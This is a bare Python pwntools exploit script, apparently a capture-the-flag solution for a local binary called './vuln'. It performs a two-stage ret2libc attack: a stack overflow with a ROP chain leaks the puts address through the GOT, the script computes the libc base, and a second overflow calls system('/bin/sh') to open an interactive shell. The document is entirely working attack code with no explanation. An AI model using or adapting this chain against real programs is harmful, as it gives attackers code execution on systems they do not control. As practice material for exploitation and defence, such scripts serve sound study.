from pwn import *
p = process('./vuln')
e = ELF('./vuln')
libc = e.libc
rop = ROP(e)
puts_plt = e.plt['puts']
main = e.symbols['main']
pop_rdi = rop.find_gadget(['pop rdi', 'ret']).address
ret = 0x000000000040101a
payload = b'a' * 0x40 + b'b' * 0x8 + p64(pop_rdi)
payload += p64(0x404000)
payload += p64(puts_plt)
payload += p64(ret)
payload += p64(main)
p.recvuntil(b'go\n')
p.send(payload)
puts_leak = p.recvline()
puts_leak = u64(puts_leak.strip().ljust(8, b'\x00'))
libc_base = puts_leak - libc.symbols['puts']
system = libc_base + libc.symbols['system']
bin_sh = next(libc.search(b"/bin/sh\x00")) + libc_base
payload = b'a' * 0x40
payload += b'b' * 8
payload += p64(pop_rdi)
payload += p64(bin_sh)
payload += p64(system)
p.recvuntil(b'go\n')
p.send(payload)
p.interactive()